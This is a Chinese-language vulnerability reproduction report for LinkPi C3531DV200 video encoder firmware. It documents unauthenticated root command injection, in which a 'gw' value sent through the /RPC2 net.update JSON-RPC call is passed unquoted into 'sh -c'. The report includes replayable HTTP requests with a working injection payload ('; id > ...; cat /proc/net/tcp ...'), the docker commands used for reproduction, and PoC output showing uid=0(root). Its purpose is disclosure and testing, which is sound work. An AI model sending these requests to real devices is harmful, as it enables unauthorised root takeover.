# VULN-appsh-onvif-gw-cmd-injection —— LinkPi C3531DV200 20260930 `/link/shell/app.sh` 未引用 `$gw` 拼入 `sh -c`（`/RPC2 net.update` 写 gw → `mk_onvif_srvd --ifs $eth` → 启动时 root 命令注入）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi C3531DV200（HiSilicon HI3531DV200，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`）
- 组件：`/link/shell/app.sh` `mk_onvif_srvd()` + `/link/bin/NetManager` RPC（`net.update`）
- 根因：
  - `NetManager` 的 JSON-RPC `net.update` 未鉴权（nginx `/RPC2` 反代 127.0.0.1:6002），接受任意 `gw` 并持久化到 `/link/config/netManager.json`。
  - `app.sh` 的 `mk_onvif_srvd` 把 `gw` 拼入 `onvif_srvd` 的 `--ifs` 参数并经 `sh -c` 执行，未引用 `$gw`。
- 触发：未认证 `POST /RPC2 net.update` 写入含 `; <cmd> ;` 的 `gw`；`app.sh start` 的 `start_monitor()` 在 `onvif_srvd` 未运行时重入 `mk_onvif_srvd`，注入的命令以 root 执行。
- 可观察现象（实测）：
  - `net.update` 返回 `{"result":true}`；`net.getState` 读回注入的 gw；`/config/netManager.json` 持久化。
  - `GET /config/onv_b4a929dd.txt` 返回 `uid=0(root)`。
  - 注入的 `/proc/net/tcp` 快照显示来自 192.168.65.1 的 ESTABLISHED :80 连接。
- 证据：`evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`（222 帧，sha256 `e6f9e4a23dba53e5e3ed8d93f859b3fe03e72fe90dcec0ba1a051732e88e77c1`）、`poc/VULN-appsh-onvif-gw-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的运行状态：`NetManager` 在运行（真机 `init.sh` 第 16 行拉起）；`app.sh start` 的 `start_monitor()` 循环在运行（`init.sh` 第 20 行）；`onvif_srvd`/`wsdd` 处于未运行状态（`start_monitor` 只在它们不运行时重入 `mk_onvif_srvd`/`mk_onvif_wsdd`）。
- 真机时序：未认证 `net.update` 写 `gw` → 重启（`init.sh` 起 NetManager → `app.sh start`）→ `mk_onvif_srvd` 用持久化 gw 拼 `sh -c` → root 注入。未认证重启入口 `relay.php system/systemReboot` 可达，但容器无 CAP_SYS_BOOT，未实测重启。
- 本实验容器内：镜像 `entry.sh` 只起 php-fpm/nginx，未走 vendor `init.sh`；用容器内 watcher（docker exec）等待 `net.getState` 的 gw 含 `;` 后按 init.sh 方式执行 `app.sh start`。镜像未改。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-c3531dv200-20260930.zip`（125,638,743 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3531DV200/rootfs/rootfs-c3531dv200-20260930.zip`，
  Last-Modified 2026-10-10 07:39:28 GMT）
  - zip sha256：`4f09bc678dfe2854eb88203683e063e550e9bdc9e30960c81f6abbce5c44c012`
  - zip 内：`rootfs.ext4`（337,222,208 字节，**Android sparse v1.0**，sha256 `e8987ed98700f16595201f18bc292dce6240d8cc743bd96bfea588f940718d47`）、
    `kernel`、`u-boot.bin`、`config`、`logo.bin/jpg`、`lcd.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=hi3531dv200`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `b4430f8cabf3956bd38a56f6f740affb39d7300266c91ce49778346442ce0455`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 4944 个文件。
  - Web 文件核对：`/link/webflex`（499 个文件）与 ENC1 / ENC1V2 20260930 逐字节一致；
    `/usr/nginx/conf`（24 个文件）逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`。
  - 与 ENC1 20260930 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）与 2 个 `.swp` 外一致；`/link/bin` 少 `Monitor`、多 `Scriptor` 与 `gdb`；
    BusyBox 为 **v1.30.1**（ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，AHD01 为 1.34.1）；
    PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-c3531dv200:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:ac0d2b4fbc39c85b1ab49e4333ad685a2764c6113e16c53d5fbcbec477094012`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（aarch64，glibc 2.29，`/lib/ld-linux-aarch64.so.1`，`/lib64/libc-2.29.so`）；
    动态链接的厂商二进制（busybox、`/link/bin/*`）在本 linux/arm64 容器原生运行；静态的厂商 php-fpm 与 nginx
    在本机 Apple-silicon VM CPU 上原生执行会 SIGILL，改用 `qemu-aarch64-static` 运行（`/usr/nginx/sbin/nginx`
    是包装脚本，把调用转给 `nginx.bin` + qemu，以覆盖 php-fpm 触发的 `nginx -s reload`）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.30.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：aarch64（aarch64-himix200-linux-gcc），glibc 2.29；ENC1 为 ARM32 uClibc。
  2. 机型配置：`group.json` `type`=C3531DV200；`hardware.json` `fac`/`model`=C3531DV200、`chip`=HI3531DV200、
     `function.remote`=false、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio25_1`、
     `mux`=`himm 0x010FF0048 0x1000`、`index`=201（ENC1 为 `himm` 型）；`config.json` 64.9K（多路 SDI/HDMI 输入）。
  3. `/link/bin/Monitor` 不存在（`app.sh` 的 `mk_mon_monitor()` 排除 chip=HI3531DV200）→ `/RPC6` 无后端；
     JSON-RPC 空指针条目改用 `/RPC2`→`/link/bin/NetManager`（同一 `JsonRPCServer` 实现）。
  4. BusyBox v1.30.1（ENC1 为 1.20.2）→ `tar` 拒绝符号链接成员，影响 `uploadPatch.php` 的 tar 解包。
  5. 本轮 21 条 VULN 迁移结果见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 按 init.sh 方式先起 NetManager，再挂一个等待 gw 含 `;` 的 watcher 触发 `app.sh start`（等价于重启后的 init.sh 顺序）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_c3531dv200_20260930 linkpi-c3531dv200:20260930
PORT=$(docker port linkpi_c3531dv200_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_c3531dv200_20260930 sh -c '. /etc/profile; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
docker exec -d linkpi_c3531dv200_20260930 sh -c '. /etc/profile; i=0; while [ $i -lt 600 ]; do gw=$(/link/shell/util/rpcclient.sh -m net.getState http://127.0.0.1:6002/RPC2 2>/dev/null | jq -r ".gw // empty" 2>/dev/null); case "$gw" in *\;*) break;; esac; usleep 200000; i=$((i+1)); done; . /etc/profile; cd /link/shell; sh /link/shell/app.sh start > /tmp/app.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-appsh-onvif-gw-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-appsh-onvif-gw-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 13 | `GET /dashboard.php` | 302 |  |
| 25 | `GET /config/onv_b4a929dd.txt` | 404 | 153 |
| 38 | `POST /RPC2` | 200 | 58 |
| 52 | `POST /RPC2` | 200 | 3424 |
| 66 | `POST /RPC2` | 200 | 3424 |
| 80 | `POST /RPC2` | 200 | 3424 |
| 94 | `POST /RPC2` | 200 | 3424 |
| 109 | `POST /RPC2` | 200 | 3424 |
| 122 | `POST /RPC2` | 200 | 3424 |
| 136 | `POST /RPC2` | 200 | 3424 |
| 150 | `POST /RPC2` | 200 | 3521 |
| 163 | `GET /config/netManager.json` | 200 | 157 |
| 175 | `GET /config/onv_b4a929dd.txt` | 404 | 153 |
| 187 | `GET /config/onv_b4a929dd.txt` | 200 | 51 |
| 199 | `GET /config/onv_src_96daf465.txt` | 200 | 6900 |
| 215 | `GET /dashboard.php` | 302 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1f6b67c438043d47fd9e8333
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=3693478bf5b3c55bb10e5bb3d8a93667; path=/
Location: /login.php
```

### 第 2 步：触发：未认证 `POST /RPC2` `net.update`，`gw` 字段里拼 `; id > /link/config/onv_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 236
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1f6b67c438043d47fd9e8333
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"eth0 & id > /link/config/onv_b4a929dd.txt; cat /proc/net/tcp > /link/config/onv_src_96daf465.txt; #\", \"interface\": {\"nmk_0f609f\": {\"ip\": \"1.2.3.4\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 3 步：确认：再取 `net.getState`，回显的 `gw` 已被写成注入串

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1f6b67c438043d47fd9e8333
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 4 步：读回：`GET /config/onv_<hex>.txt` → `uid=0(root)`

```http
GET /config/onv_b4a929dd.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1f6b67c438043d47fd9e8333
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 5 步：来源：`GET /config/onv_src_<hex>.txt`（注入的 `cat /proc/net/tcp`）

```http
GET /config/onv_src_96daf465.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1f6b67c438043d47fd9e8333
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  44: 150011AC:0050 0141A8C0:5D2F 01 00000000:00000000 00:00000000 00000000     0        0 453877915 1 0000000000a792a7 20 4 31 10 -1
```

## 5. 判定依据（证据）

- `evidence/VULN-appsh-onvif-gw-cmd-injection.pcap`：**222 帧**；sha256 `e6f9e4a23dba53e5e3ed8d93f859b3fe03e72fe90dcec0ba1a051732e88e77c1`
- nonce：`RV-1f6b67c438043d47fd9e8333`（MANIFEST 同名；PCAP 原始字节出现 **16** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57585`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/onv_b4a929dd.txt -> 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /RPC2 net.update accepted unauthenticated: HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": true\n}\n'` |
| PASS | `sync: net.getState() returns the attacker gw (read by rpcclient.sh): gw='eth0 & id > /link/config/onv_b4a929dd.txt; cat /proc/net/tcp > /link/config/onv_'` |
| PASS | `persist: GET /config/netManager.json contains the attacker gw (survives reboot): HTTP 200 len=157` |
| PASS | `verify: GET /config/onv_b4a929dd.txt -> uid=0(root) (app.sh mk_onvif_srvd unquoted --ifs $gw): HTTP 200 body='uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: injected /proc/net/tcp snapshot shows ESTABLISHED :80 from non-loopback peer: peers=[('172.17.0.21', 80, '192.168.65.1', 23855)]` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启路径（容器无法 reboot）。
- `onvif_srvd` 已运行时 `start_monitor` 不重入该分支的行为（真机重启后首个循环满足未运行条件）。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-appsh-onvif-gw-cmd-injection.md`
